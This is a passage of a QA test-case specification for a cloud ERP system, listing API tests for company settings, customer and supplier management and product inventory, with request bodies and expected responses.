| TC-COMP-018 | Company Setup | Remove company logo | Owner logged in, logo exists | 1. DELETE /api/company/logo | 200, company.logoUrl = null, previous file deleted from storage |
| TC-COMP-019 | Company Setup | Set currency settings | Owner logged in | 1. PATCH /api/company {"currency":{"code":"NPR","symbol":"Rs.","decimalPlaces":2,"format":"symbol_prefix"}} | 200, company.currency updated |
| TC-COMP-020 | Company Setup | Set currency to non-NPR (USD) | Owner logged in | 1. PATCH /api/company {"currency":{"code":"USD","symbol":"$","decimalPlaces":2}} | 200, multi-currency allowed |
| TC-COMP-021 | Company Setup | Set invalid currency code | Owner logged in | 1. PATCH /api/company {"currency":{"code":"XYZ","symbol":"@","decimalPlaces":2}} | 400, error: "Invalid currency code" |
| TC-COMP-022 | Company Setup | Set timezone to Asia/Kathmandu | Owner logged in | 1. PATCH /api/company {"timezone":"Asia/Kathmandu"} | 200, company.timezone = "Asia/Kathmandu" |
| TC-COMP-023 | Company Setup | Set invalid timezone | Owner logged in | 1. PATCH /api/company {"timezone":"Mars/Olympus"} | 400, error: "Invalid timezone" |
| TC-COMP-024 | Company Setup | Set fiscal year (Nepali FY starting Shrawan) | Owner logged in | 1. PATCH /api/company {"fiscalYear":{"startMonth":4,"startDay":16,"endMonth":3,"endDay":15}} | 200, company.fiscalYear configured for Nepali FY 2081/82 |
| TC-COMP-025 | Company Setup | Set fiscal year with invalid month range | Owner logged in | 1. PATCH /api/company {"fiscalYear":{"startMonth":13,"startDay":1}} | 400, error: "Invalid month, must be 1-12" |
| TC-COMP-026 | Company Setup | Create branch | Owner logged in | 1. POST /api/company/branches {"name":"Kathmandu Branch","address":{"city":"Kathmandu"},"phone":"01-4xxxxx"} | 201, branch created with id, name, address |
| TC-COMP-027 | Company Setup | Create branch with duplicate name | Owner logged in, branch "Main" exists | 1. POST /api/company/branches {"name":"Main","address":{"city":"Lalitpur"}} | 409, error: "Branch with this name already exists" |
| TC-COMP-028 | Company Setup | Create branch exceeding max limit (10) | Owner logged in, 10 branches exist | 1. POST /api/company/branches {"name":"11th Branch"} | 400, error: "Maximum 10 branches allowed per workspace" |
| TC-COMP-029 | Company Setup | List all branches | Owner logged in, 3 branches exist | 1. GET /api/company/branches | 200, array of 3 branch objects |
| TC-COMP-030 | Company Setup | Update branch details | Owner logged in, branch exists | 1. PATCH /api/company/branches/{branchId} {"name":"Updated Branch","phone":"01-5xxxxx"} | 200, branch.name and branch.phone updated |
| TC-COMP-031 | Company Setup | Delete branch without associated transactions | Owner logged in, empty branch | 1. DELETE /api/company/branches/{branchId} | 200, branch removed |
| TC-COMP-032 | Company Setup | Delete branch with associated transactions | Owner logged in, branch has sales | 1. DELETE /api/company/branches/{branchId} | 409, error: "Cannot delete branch with existing transactions" |
| TC-COMP-033 | Company Setup | Get company profile | Owner logged in | 1. GET /api/company | 200, company object with all settings |
| TC-COMP-034 | Company Setup | Get company profile without settings.manage | User without settings permission | 1. GET /api/company | 403, error: "Permission denied: settings.manage required" |
| TC-COMP-035 | Company Setup | Update default tax settings | Owner logged in | 1. PATCH /api/company {"taxSettings":{"defaultVatRate":13,"enableTds":true,"tdsRate":1.5}} | 200, company.taxSettings updated |
| TC-COMP-036 | Company Setup | Set default language to Nepali | Owner logged in | 1. PATCH /api/company {"locale":"ne-NP"} | 200, company.locale = "ne-NP" |
| TC-COMP-037 | Company Setup | Update phone number | Owner logged in | 1. PATCH /api/company {"phone":"01-4xxxxx","mobile":"98xxxxxxxx"} | 200, company.phone and company.mobile updated |
| TC-COMP-038 | Company Setup | Update email in company profile | Owner logged in | 1. PATCH /api/company {"email":"info@newco.com"} | 200, company.email = "info@newco.com" (distinct from user email) |
| TC-COMP-039 | Company Setup | Update company with invalid phone format | Owner logged in | 1. PATCH /api/company {"phone":"invalid"} | 400, error: "Invalid phone number format" |
| TC-COMP-040 | Company Setup | Company settings persisted in settings collection | Owner logged in | 1. PATCH /api/company {"businessName":"Persist Test"} 2. GET /api/company | 200, businessName = "Persist Test", DB settings collection has matching document |

### Customer & Supplier (80 Test Cases)

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|---|---|---|---|---|---|
| TC-PARTY-001 | Customer & Supplier | Create Customer with minimum fields | Owner logged in | 1. POST /api/parties {"name":"Hari Sharma","type":"Customer"} | 201, party created with id PTY-{hex}, type = "Customer" |
| TC-PARTY-002 | Customer & Supplier | Create Customer with credit limit | Owner logged in | 1. POST /api/parties {"name":"Sita Gurung","type":"Customer","creditLimit":50000,"creditDays":30} | 201, creditLimit=50000, creditDays=30, availableCredit=50000 |
| TC-PARTY-003 | Customer & Supplier | Create Supplier with PAN/GST | Owner logged in | 1. POST /api/parties {"name":"Himal Traders","type":"Supplier","panNumber":"302891234","contactPerson":"Rajesh Shrestha"} | 201, panNumber=302891234, contactPerson stored |
| TC-PARTY-004 | Customer & Supplier | Create party with type "Both" | Owner logged in | 1. POST /api/parties {"name":"Dual Purpose Traders","type":"Both"} | 201, type normalized to "Both", party appears in customer and supplier lists |
| TC-PARTY-005 | Customer & Supplier | Create party with type in lowercase "customer" | Owner logged in | 1. POST /api/parties {"name":"Lowercase Test","type":"customer"} | 201, type normalized to "Customer" (PascalCase) |
| TC-PARTY-006 | Customer & Supplier | Create party with type in mixed case "SUPPLIER" | Owner logged in | 1. POST /api/parties {"name":"Uppercase Test","type":"SUPPLIER"} | 201, type normalized to "Supplier" |
| TC-PARTY-007 | Customer & Supplier | Create party with invalid type | Owner logged in | 1. POST /api/parties {"name":"Invalid Party","type":"Vendor"} | 400, error: "Invalid party type. Must be Customer, Supplier, or Both." |
| TC-PARTY-008 | Customer & Supplier | Create Customer with email | Owner logged in | 1. POST /api/parties {"name":"Email Customer","type":"Customer","email":"cust@email.com"} | 201, email stored as "cust@email.com" |
| TC-PARTY-009 | Customer & Supplier | Create Customer with phone | Owner logged in | 1. POST /api/parties {"name":"Phone Customer","type":"Customer","phone":"98xxxxxxxx"} | 201, phone stored |
| TC-PARTY-010 | Customer & Supplier | Create Customer with duplicate email in same workspace | Party with email "dup@test.com" exists | 1. POST /api/parties {"name":"Duplicate Email","type":"Customer","email":"dup@test.com"} | 409, error: "A party with this email already exists in the workspace" |
| TC-PARTY-011 | Customer & Supplier | Create Customer with duplicate phone in same workspace | Party with phone "98xxxxxxxx" exists | 1. POST /api/parties {"name":"Duplicate Phone","type":"Customer","phone":"98xxxxxxxx"} | 409, error: "A party with this phone already exists in the workspace" |
| TC-PARTY-012 | Customer & Supplier | Duplicate email allowed across different workspaces | Party in workspace A has email "test@test.com" | 1. POST /api/parties (workspace B) {"name":"Cross Tenant","type":"Customer","email":"test@test.com"} | 201, duplicate email allowed across workspaces |
| TC-PARTY-013 | Customer & Supplier | Create party with all optional fields | Owner logged in | 1. POST /api/parties {"name":"Full Party","type":"Customer","email":"full@party.com","phone":"01-4xxxxx","mobile":"98xxxxxxxx","panNumber":"302891234","address":{"city":"Kathmandu"},"creditLimit":100000,"creditDays":45,"openingBalance":5000,"note":"Preferred customer"} | 201, all fields persisted |
| TC-PARTY-014 | Customer & Supplier | Create party without name | Owner logged in | 1. POST /api/parties {"type":"Customer"} | 400, validation error: "name is required" |
| TC-PARTY-015 | Customer & Supplier | Create party without type | Owner logged in | 1. POST /api/parties {"name":"No Type Party"} | 400, validation error: "type is required" |
| TC-PARTY-016 | Customer & Supplier | Create party with name exceeding 200 chars | Owner logged in | 1. POST /api/parties {"name":"X".repeat(201),"type":"Customer"} | 400, validation error on name length |
| TC-PARTY-017 | Customer & Supplier | Get all parties (list) | Owner logged in, 5 parties exist | 1. GET /api/parties | 200, array of 5 party objects with id, name, type, email, phone, creditLimit |
| TC-PARTY-018 | Customer & Supplier | Get parties filtered by type=Customer | 3 Customers + 2 Suppliers exist | 1. GET /api/parties?type=Customer | 200, only 3 Customer-type parties returned |
| TC-PARTY-019 | Customer & Supplier | Get parties filtered by type=Both | 1 Both + 2 Customers exist | 1. GET /api/parties?type=Both | 200, exactly 1 Both-type party returned |
| TC-PARTY-020 | Customer & Supplier | Search parties by name partial match | Party "Himal Traders" exists | 1. GET /api/parties?search=Himal | 200, "Himal Traders" in results (case-insensitive) |
| TC-PARTY-021 | Customer & Supplier | Search parties by phone | Party with phone "98xxxxxxxx" exists | 1. GET /api/parties?search=98xxxxxxxx | 200, matching party returned |
| TC-PARTY-022 | Customer & Supplier | Search parties by PAN | Party with PAN "302891234" exists | 1. GET /api/parties?search=302891234 | 200, matching party returned |
| TC-PARTY-023 | Customer & Supplier | Search with no matches | No matching party | 1. GET /api/parties?search=nonexistent | 200, empty array [] |
| TC-PARTY-024 | Customer & Supplier | Get single party by ID | Party PTY-{hex} exists | 1. GET /api/parties/PTY-{hex} | 200, full party object with all fields, including ledger summary |
| TC-PARTY-025 | Customer & Supplier | Get single party with ledger transactions | Party has 3 sales transactions | 1. GET /api/parties/PTY-{hex} | 200, party has ledgerSummary with totalDue, totalPaid, balance, lastTransactionDate |
| TC-PARTY-026 | Customer & Supplier | Get non-existent party | None | 1. GET /api/parties/PTY-0000nonexistent | 404, error: "Party not found" |
| TC-PARTY-027 | Customer & Supplier | Update party name | Party exists | 1. PATCH /api/parties/PTY-{hex} {"name":"Updated Name"} | 200, party.name = "Updated Name" |
| TC-PARTY-028 | Customer & Supplier | Update party type Customerâ†’Both | Party originally "Customer" | 1. PATCH /api/parties/PTY-{hex} {"type":"Both"} | 200, type changed to "Both", party now appears in both customer/supplier contexts |
| TC-PARTY-029 | Customer & Supplier | Update party type Supplierâ†’Both | Party originally "Supplier" | 1. PATCH /api/parties/PTY-{hex} {"type":"Both"} | 200, type changed to "Both" |
| TC-PARTY-030 | Customer & Supplier | Update party type Bothâ†’Customer | Party originally "Both" | 1. PATCH /api/parties/PTY-{hex} {"type":"Customer"} | 200, type changed to "Customer" |
| TC-PARTY-031 | Customer & Supplier | Update credit limit | Party with existing credit | 1. PATCH /api/parties/PTY-{hex} {"creditLimit":200000} | 200, creditLimit=200000, availableCredit recalculated |
| TC-PARTY-032 | Customer & Supplier | Update credit limit to zero (remove limit) | Party with creditLimit=50000 | 1. PATCH /api/parties/PTY-{hex} {"creditLimit":0} | 200, creditLimit=0 means no credit limit enforcement |
| TC-PARTY-033 | Customer & Supplier | Update party email to duplicate | Party PTY-A has email "a@test.com", PTY-B has email "b@test.com" | 1. PATCH /api/parties/PTY-A {"email":"b@test.com"} | 409, error: "A party with this email already exists" |
| TC-PARTY-034 | Customer & Supplier | Update party phone to duplicate | Party PTY-A has phone "98-11111111", PTY-B has phone "98-22222222" | 1. PATCH /api/parties/PTY-A {"phone":"98-22222222"} | 409, error: "A party with this phone already exists" |
| TC-PARTY-035 | Customer & Supplier | Update party PAN to invalid format | Party exists | 1. PATCH /api/parties/PTY-{hex} {"panNumber":"invalid"} | 400, error: "Invalid PAN number format" |
| TC-PARTY-036 | Customer & Supplier | Update party address | Party exists | 1. PATCH /api/parties/PTY-{hex} {"address":{"city":"Biratnagar","state":"Koshi"}} | 200, party.address updated |
| TC-PARTY-037 | Customer & Supplier | Delete party without transactions | Party exists, no ledger entries | 1. DELETE /api/parties/PTY-{hex} | 200, party removed, soft-deleted with deletedAt timestamp |
| TC-PARTY-038 | Customer & Supplier | Delete party with transactions (cascade check) | Party has 3 ledger entries | 1. DELETE /api/parties/PTY-{hex} | 409, error: "Cannot delete party with existing ledger entries. Deactivate instead." |
| TC-PARTY-039 | Customer & Supplier | Delete non-existent party | None | 1. DELETE /api/parties/PTY-0000nonexistent | 404, error: "Party not found" |
| TC-PARTY-040 | Customer & Supplier | Deactivate party (soft delete) | Party with transactions exists | 1. PATCH /api/parties/PTY-{hex} {"status":"inactive"} | 200, party.status = "inactive", party excluded from active lists but ledger preserved |
| TC-PARTY-041 | Customer & Supplier | Credit limit enforcement on sale exceeds limit | Party creditLimit=50000, outstanding=30000 | 1. POST /api/sales {"partyId":"PTY-{hex}","items":[...],"total":25000} | 400, error: "Sale exceeds available credit. Available: 20000, Sale: 25000" |
| TC-PARTY-042 | Customer & Supplier | Credit limit enforcement on sale within limit | Party creditLimit=50000, outstanding=30000 | 1. POST /api/sales {"partyId":"PTY-{hex}","items":[...],"total":20000} | 201, sale created, availableCredit decreases to 0 |
| TC-PARTY-043 | Customer & Supplier | Credit limit enforcement on sale with zero limit | Party creditLimit=0 (no limit) | 1. POST /api/sales {"partyId":"PTY-{hex}","items":[...],"total":1000000} | 201, sale allowed (no credit limit enforcement) |
| TC-PARTY-044 | Customer & Supplier | Credit limit recalc after payment received | Party creditLimit=50000, outstanding=30000, available=20000 | 1. POST /api/payments {"partyId":"PTY-{hex}","amount":10000} | 200, outstanding drops to 20000, availableCredit increases to 30000 |
| TC-PARTY-045 | Customer & Supplier | Get party ledger with transactions | Party has 5 transactions | 1. GET /api/parties/PTY-{hex}/ledger | 200, array of 5 ledger entries with date, type (sale/payment/return), referenceNo, debit, credit, balance |
| TC-PARTY-046 | Customer & Supplier | Party ledger running balance accuracy | 3 transactions: opening 5000, sale 3000, payment 2000 | 1. GET /api/parties/PTY-{hex}/ledger | 200, balances: 5000, 8000, 6000 (running balance correct) |
| TC-PARTY-047 | Customer & Supplier | Party ledger filtered by date range | Party has transactions across 3 months | 1. GET /api/parties/PTY-{hex}/ledger?from=2026-01-01&to=2026-01-31 | 200, only January 2026 entries returned |
| TC-PARTY-048 | Customer & Supplier | Party ledger pagination | Party has 50 transactions | 1. GET /api/parties/PTY-{hex}/ledger?page=2&pageSize=10 | 200, entries 11-20 returned, total count = 50 |
| TC-PARTY-049 | Customer & Supplier | Opening balance carry-forward to new fiscal year | Party has balance 25000 at FY end | 1. Close fiscal year 2. GET /api/parties/PTY-{hex}/ledger?fiscalYear=2082/83 | 200, first entry is opening balance = 25000 (carried forward) |
| TC-PARTY-050 | Customer & Supplier | Zero opening balance carry-forward | Party has zero balance at FY end | 1. Close fiscal year 2. GET /api/parties/PTY-{hex}/ledger?fiscalYear=2082/83 | 200, no opening balance entry (balance is zero) |
| TC-PARTY-051 | Customer & Supplier | Import parties from CSV (bulk create) | Owner logged in | 1. POST /api/parties/import (multipart CSV with name,type,email,phone headers) | 201, response with importResult: totalRows, successCount, failureCount, errors[] |
| TC-PARTY-052 | Customer & Supplier | Import CSV with all valid rows | CSV with 5 valid parties | 1. POST /api/parties/import (CSV, 5 rows) | 201, successCount=5, all parties created |
| TC-PARTY-053 | Customer & Supplier | Import CSV with mixed valid/invalid rows | CSV: 3 valid, 2 missing name | 1. POST /api/parties/import | 201, successCount=3, failureCount=2, errors detail row numbers and reasons |
| TC-PARTY-054 | Customer & Supplier | Import CSV with duplicate emails | CSV with 2 rows same email | 1. POST /api/parties/import | 201, first row imported, second row fails with DUPLICATE_EMAIL |
| TC-PARTY-055 | Customer & Supplier | Import CSV exceeding max rows (500) | CSV with 501 rows | 1. POST /api/parties/import | 400, error: "Maximum 500 rows per import" |
| TC-PARTY-056 | Customer & Supplier | Import CSV without required columns | CSV missing "type" column | 1. POST /api/parties/import | 400, error: "CSV must contain 'type' column" |
| TC-PARTY-057 | Customer & Supplier | Import CSV with invalid file format | Upload .xlsx file | 1. POST /api/parties/import (file.xlsx) | 400, error: "File must be a CSV" |
| TC-PARTY-058 | Customer & Supplier | Export parties as CSV | Owner logged in, 10 parties exist | 1. GET /api/parties/export | 200, CSV file download with Content-Type text/csv, headers = name,type,email,phone,panNumber,creditLimit |
| TC-PARTY-059 | Customer & Supplier | Export parties filtered by type | 5 Customers + 5 Suppliers | 1. GET /api/parties/export?type=Customer | 200, CSV contains only 5 Customer rows |
| TC-PARTY-060 | Customer & Supplier | Export empty party list | No parties in workspace | 1. GET /api/parties/export | 200, CSV with headers only (no data rows) |
| TC-PARTY-061 | Customer & Supplier | Export with search filter | Parties with "Himal" in name | 1. GET /api/parties/export?search=Himal | 200, CSV only contains parties matching "Himal" |
| TC-PARTY-062 | Customer & Supplier | Access parties endpoint without permission | User without parties.manage | 1. GET /api/parties | 403, error: "Permission denied: parties.manage required" |
| TC-PARTY-063 | Customer & Supplier | Create party without parties.manage | User without parties.manage | 1. POST /api/parties {"name":"Test","type":"Customer"} | 403, error: "Permission denied: parties.manage required" |
| TC-PARTY-064 | Customer & Supplier | Cross-tenant party isolation | Workspace A and B exist | 1. Login A 2. GET /api/parties (A has 3 parties) 3. Login B | User A sees 3 parties, User B sees 0 parties |
| TC-PARTY-065 | Customer & Supplier | Party ID format validation | Party created | 1. GET /api/parties/PTY-{hex} | id matches pattern ^PTY-[a-f0-9]{24}$ |
| TC-PARTY-066 | Customer & Supplier | Create supplier with opening balance credit | Owner logged in | 1. POST /api/parties {"name":"Supplier OB","type":"Supplier","openingBalance":-15000} | 201, openingBalance=-15000 shown as credit (we owe supplier) |
| TC-PARTY-067 | Customer & Supplier | Create customer with opening balance debit | Owner logged in | 1. POST /api/parties {"name":"Customer OB","type":"Customer","openingBalance":10000} | 201, openingBalance=10000 shown as debit (customer owes us) |
| TC-PARTY-068 | Customer & Supplier | Party ledger includes opening balance as first entry | Party with openingBalance=5000 | 1. GET /api/parties/PTY-{hex}/ledger | 200, first entry is type="opening_balance", debit=5000, balance=5000 |
| TC-PARTY-069 | Customer & Supplier | Update opening balance after transactions exist | Party with transactions | 1. PATCH /api/parties/PTY-{hex} {"openingBalance":20000} | 400, error: "Cannot change opening balance after transactions exist" |
| TC-PARTY-070 | Customer & Supplier | Update opening balance when no transactions | Party with 0 transactions | 1. PATCH /api/parties/PTY-{hex} {"openingBalance":20000} | 200, openingBalance updated, ledger adjusted |
| TC-PARTY-071 | Customer & Supplier | Parties list sorted by name default | Parties: Zebra, Alpha, Moon | 1. GET /api/parties?sort=name | 200, order: Alpha, Moon, Zebra |
| TC-PARTY-072 | Customer & Supplier | Parties list sorted by createdAt descending | Parties created sequentially | 1. GET /api/parties?sort=createdAt&order=desc | 200, newest party first |
| TC-PARTY-073 | Customer & Supplier | Paginated party list | 25 parties exist | 1. GET /api/parties?page=1&pageSize=10 | 200, 10 items, total=25, pageCount=3 |
| TC-PARTY-074 | Customer & Supplier | Inactive party excluded from list by default | 1 party deactivated | 1. GET /api/parties | 200, inactive party not included |
| TC-PARTY-075 | Customer & Supplier | Include inactive parties with status filter | 1 deactivated party | 1. GET /api/parties?status=inactive | 200, only deactivated parties returned |
| TC-PARTY-076 | Customer & Supplier | Party summary endpoint | Owner logged in, 10 parties | 1. GET /api/parties/summary | 200, summary object: totalParties, totalCustomers, totalSuppliers, totalBoth, totalOutstanding, totalCreditLimit |
| TC-PARTY-077 | Customer & Supplier | Customer with credit days configured | Party creditDays=30 | 1. POST /api/sales {"partyId":"PTY-{hex}","items":[...],"total":10000} | 201, invoice dueDate = currentDate + 30 days |
| TC-PARTY-078 | Customer & Supplier | Supplier list excluded from customer dropdown | Party of type "Supplier" | 1. GET /api/parties?context=customer | 200, Supplier-type parties excluded |
| TC-PARTY-079 | Customer & Supplier | Batch update party status (activate/deactivate) | Owner logged in, 3 parties selected | 1. POST /api/parties/batch/status {"partyIds":["PTY-aaa","PTY-bbb","PTY-ccc"],"status":"inactive"} | 200, all 3 parties set to inactive |
| TC-PARTY-080 | Customer & Supplier | Audit log for party CRUD | Party created, updated, attempted deletion | 1. GET /api/audit-logs?entity=party | 200, audit entries for party_created, party_updated, party_delete_attempted |

---

## Revision History

| Version | Date | Author | Changes |
| --- | --- | --- | --- |
| 1.0 | 2026-06-27 | QA Engineering | Initial release â€” 260 test cases across 5 modules |

## Module 2: Inventory, Purchases, Sales, Expenses

**Source**: [03b-inventory-purchase-sales.md](./03b-inventory-purchase-sales.md)

# RhinoKhata Cloud ERP — Test Cases: Inventory, Purchases, Sales, Expenses

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|--------|--------|-------------|--------------|------------|----------------|
| TC-INV-001 | Inventory | Create a new product with all required fields | User logged in with inventory.manage permission | POST /api/inventory with body: { "name": "Cement 50kg", "sku": "CEM-50", "barcode": "8901234567890", "brand": "UltraTech", "category": "Building Materials", "unit": "pcs", "stock": 500, "reorderLevel": 50, "price": 380.00, "costPrice": 320.00, "taxRate": 13, "supplier": "PTY-abc123", "location": "Warehouse A", "active": true, "maxStock": 2000, "status": "InStock" } | 201 Created with response containing id field matching pattern PRD-{hex} |
| TC-INV-002 | Inventory | Create a product with duplicate SKU | Existing product with SKU CEM-50 | POST /api/inventory with body: { "name": "Cement 50kg Premium", "sku": "CEM-50", "barcode": "8901234567891", "category": "Building Materials", "unit": "pcs", "stock": 100, "reorderLevel": 10, "price": 400.00, "costPrice": 340.00 } | 409 Conflict with error message indicating duplicate SKU |
| TC-INV-003 | Inventory | Create a product with duplicate barcode | Existing product with barcode 8901234567890 | POST /api/inventory with body: { "name": "Cement 50kg Duplicate", "sku": "CEM-51", "barcode": "8901234567890", "category": "Building Materials", "unit": "pcs", "stock": 100, "reorderLevel": 10, "price": 400.00, "costPrice": 340.00 } | 409 Conflict with error message indicating duplicate barcode |
| TC-INV-004 | Inventory | Create a product without name field | User logged in with inventory.manage permission | POST /api/inventory with body: { "sku": "CEM-52", "barcode": "8901234567892", "category": "Building Materials", "unit": "pcs", "stock": 100, "reorderLevel": 10, "price": 380.00 } | 400 Bad Request with error message indicating name is required |
| TC-INV-005 | Inventory | Create a product with negative stock | User logged in with inventory.manage permission | POST /api/inventory with body: { "name": "Test Product", "sku": "TST-001", "barcode": "8901234567893", "category": "General", "unit": "pcs", "stock": -10, "reorderLevel": 5, "price": 100.00 } | 400 Bad Request with error message indicating stock cannot be negative |
| TC-INV-006 | Inventory | Create a product with negative price | User logged in with inventory.manage permission | POST /api/inventory with body: { "name": "Test Product", "sku": "TST-002", "barcode": "8901234567894", "category": "General", "unit": "pcs", "stock": 100, "reorderLevel": 5, "price": -50.00 } | 400 Bad Request with error message indicating price must be positive |
| TC-INV-007 | Inventory | Create a product without inventory.manage permission | User logged in without inventory.manage permission | POST /api/inventory with body: { "name": "Cement 50kg", "sku": "CEM-53", "barcode": "8901234567895", "category": "Building Materials", "unit": "pcs", "stock": 100, "reorderLevel": 10, "price": 380.00 } | 403 Forbidden |
| TC-INV-008 | Inventory | Get all products with default pagination | At least 25 products exist in inventory | GET /api/inventory | 200 OK with array of products, total field, page=1, limit=20 |
| TC-INV-009 | Inventory | Get all products with custom pagination | 100 products exist in inventory | GET /api/inventory?page=2&limit=10 | 200 OK with 10 products, page=2 |
| TC-INV-010 | Inventory | Get product by valid ID | Product with id PRD-abc123 exists | GET /api/inventory/PRD-abc123 | 200 OK with full product object including all fields |
| TC-INV-011 | Inventory | Get product by non-existent ID | No product with id PRD-invalid exists | GET /api/inventory/PRD-invalid | 404 Not Found |
| TC-INV-012 | Inventory | Get product with malformed ID | No ID pattern match | GET /api/inventory/INVALID-ID-FORMAT | 400 Bad Request or 404 Not Found |
| TC-INV-013 | Inventory | Update product name and price | Product PRD-abc123 exists | PATCH /api/inventory/PRD-abc123 with body: { "name": "Cement 50kg Updated", "price": 395.00 } | 200 OK with updated name and price |
| TC-INV-014 | Inventory | Update product SKU to already existing SKU | Product PRD-abc123 exists, another product uses SKU CEM-50 | PATCH /api/inventory/PRD-abc123 with body: { "sku": "CEM-50" } | 409 Conflict with error message indicating duplicate SKU |
| TC-INV-015 | Inventory | Update product to set stock to zero | Product PRD-abc123 exists with stock 500 | PATCH /api/inventory/PRD-abc123 with body: { "stock": 0 } | 200 OK with stock set to 0 and status set to OutOfStock |
| TC-INV-016 | Inventory | Update non-existent product | No product with id PRD-invalid exists | PATCH /api/inventory/PRD-invalid with body: { "name": "Updated Name" } | 404 Not Found |
| TC-INV-017 | Inventory | Update product without permission | User logged in without inventory.manage permission | PATCH /api/inventory/PRD-abc123 with body: { "name": "Hacked Name" } | 403 Forbidden |
| TC-INV-018 | Inventory | Delete an existing product | Product PRD-abc123 exists with no linked transactions | DELETE /api/inventory/PRD-abc123 | 200 OK or 204 No Content |
| TC-INV-019 | Inventory | Delete product linked to purchase order | Product PRD-abc123 exists and is referenced in an open purchase order | DELETE /api/inventory/PRD-abc123 | 409 Conflict with error message indicating product is referenced in active purchase orders |
| TC-INV-020 | Inventory | Delete product linked to sales order | Product PRD-abc123 exists and is referenced in an open sales order | DELETE /api/inventory/PRD-abc123 | 409 Conflict with error message indicating product is referenced in active sales orders |
| TC-INV-021 | Inventory | Delete non-existent product | No product with id PRD-invalid exists | DELETE /api/inventory/PRD-invalid | 404 Not Found |
| TC-INV-022 | Inventory | Delete product without permission | User logged in without inventory.manage permission | DELETE /api/inventory/PRD-abc123 | 403 Forbidden |
| TC-INV-023 | Inventory | Search products by name | Products exist with names containing Cement | GET /api/inventory?search=Cement | 200 OK with products whose name contains Cement |
| TC-INV-024 | Inventory | Search products by SKU | Product with SKU CEM-50 exists | GET /api/inventory?search=CEM-50 | 200 OK with array containing exactly the product with SKU CEM-50 |
| TC-INV-025 | Inventory | Search products by barcode | Product with barcode 8901234567890 exists | GET /api/inventory?search=8901234567890 | 200 OK with array containing exactly the product with that barcode |
| TC-INV-026 | Inventory | Search with no matches | No product matches ZZZZNONEXISTENT | GET /api/inventory?search=ZZZZNONEXISTENT | 200 OK with empty array |
| TC-INV-027 | Inventory | Filter products by category | Products exist in category Building Materials | GET /api/inventory?category=Building+Materials | 200 OK with products only having that category |
| TC-INV-028 | Inventory | Filter products by status InStock | Products with various statuses exist | GET /api/inventory?status=InStock | 200 OK with products only having status InStock |
| TC-INV-029 | Inventory | Filter products by status LowStock | Products with stock <= reorderLevel exist | GET /api/inventory?status=LowStock | 200 OK with products only having status LowStock |
| TC-INV-030 | Inventory | Filter products by status OutOfStock | Products with stock <= 0 exist | GET /api/inventory?status=OutOfStock | 200 OK with products only having status OutOfStock |
| TC-INV-031 | Inventory | Filter products by supplier | Products exist with supplier PTY-supplier1 | GET /api/inventory?supplier=PTY-supplier1 | 200 OK with products only having that supplier |
| TC-INV-032 | Inventory | Filter products by active status | Active and inactive products exist | GET /api/inventory?active=true | 200 OK with products only having active=true |
| TC-INV-033 | Inventory | Filter products by inactive | Active and inactive products exist | GET /api/inventory?active=false | 200 OK with products only having active=false |
| TC-INV-034 | Inventory | Sort products by name ascending | Multiple products exist | GET /api/inventory?sort=name&order=asc | 200 OK with products sorted by name ascending |
| TC-INV-035 | Inventory | Sort products by price descending | Multiple products with varying prices | GET /api/inventory?sort=price&order=desc | 200 OK with products sorted by price descending |
| TC-INV-036 | Inventory | Sort products by stock ascending | Multiple products with varying stock | GET /api/inventory?sort=stock&order=asc | 200 OK with products sorted by stock ascending |
| TC-INV-037 | Inventory | Sort products by created date descending | Products created at different times | GET /api/inventory?sort=createdAt&order=desc | 200 OK with most recently created first |
| TC-INV-038 | Inventory | Product stock status set to InStock automatically | Product has stock > reorderLevel | POST /api/inventory with body: { "name": "Bricks Pack", "sku": "BRK-001", "barcode": "8901234567896", "unit": "pcs", "stock": 1000, "reorderLevel": 100, "price": 50.00 } | 201 Created with status field set to InStock |
| TC-INV-039 | Inventory | Product stock status set to LowStock automatically | Product has stock <= reorderLevel but > 0 | POST /api/inventory with body: { "name": "Nails Box", "sku": "NAIL-001", "barcode": "8901234567897", "unit": "pcs", "stock": 10, "reorderLevel": 20, "price": 5.00 } | 201 Created with status field set to LowStock |
| TC-INV-040 | Inventory | Product stock status set to OutOfStock automatically | Product has stock <= 0 | POST /api/inventory with body: { "name": "Paint Can", "sku": "PNT-001", "barcode": "8901234567898", "unit": "pcs", "stock": 0, "reorderLevel": 10, "price": 250.00 } | 201 Created with status field set to OutOfStock |
| TC-INV-041 | Inventory | Stock status changes from InStock to LowStock after stock reduction | Product PRD-abc123 has stock=50, reorderLevel=20 | PATCH /api/inventory/PRD-abc123 with body: { "stock": 15 } | 200 OK with stock=15 and status changed to LowStock |
| TC-INV-042 | Inventory | Stock status changes from LowStock to OutOfStock after stock reaches zero | Product PRD-abc123 has stock=10, reorderLevel=20 | PATCH /api/inventory/PRD-abc123 with body: { "stock": 0 } | 200 OK with stock=0 and status changed to OutOfStock |
| TC-INV-043 | Inventory | Stock status changes from OutOfStock to InStock after stock addition | Product PRD-abc123 has stock=0, reorderLevel=20 | PATCH /api/inventory/PRD-abc123 with body: { "stock": 100 } | 200 OK with stock=100 and status changed to InStock |
| TC-INV-044 | Inventory | Update product stock to exceed maxStock | Product PRD-abc123 exists with maxStock=2000, stock=1900 | PATCH /api/inventory/PRD-abc123 with body: { "stock": 2500 } | 200 OK with stock=2500 (warning may be returned) |
| TC-INV-045 | Inventory | Bulk create products | User logged in with inventory.manage permission | POST /api/inventory/bulk with 2 valid product objects | 201 Created with array of created products, each with id matching PRD-{hex} |
| TC-INV-046 | Inventory | Bulk create with duplicate SKU in same request | User logged in with inventory.manage permission | POST /api/inventory/bulk with 2 products having same SKU | 409 Conflict with error message indicating duplicate SKU |
| TC-INV-047 | Inventory | Create product with taxRate exceeding 100 | User logged in with inventory.manage permission | POST /api/inventory with taxRate=150 | 400 Bad Request with error indicating taxRate must be between 0 and 100 |
| TC-INV-048 | Inventory | Create product with taxRate 0 (zero-rated) | User logged in with inventory.manage permission | POST /api/inventory with taxRate=0 | 201 Created with taxRate set to 0 |
| TC-INV-049 | Inventory | Create product without unit | User logged in with inventory.manage permission | POST /api/inventory without unit field | 400 Bad Request with error indicating unit is required |
| TC-INV-050 | Inventory | Create product with unit kg | User logged in with inventory.manage permission | POST /api/inventory with unit=kg | 201 Created with unit set to kg |
| TC-INV-051 | Inventory | Create product with unit liter | User logged in with inventory.manage permission | POST /api/inventory with unit=liter | 201 Created with unit set to liter |
| TC-INV-052 | Inventory | Create inventory category | User logged in with inventory.manage permission | POST /api/inventory/categories with body: { "name": "Building Materials", "description": "Cement, bricks, sand, etc." } | 201 Created with id field |
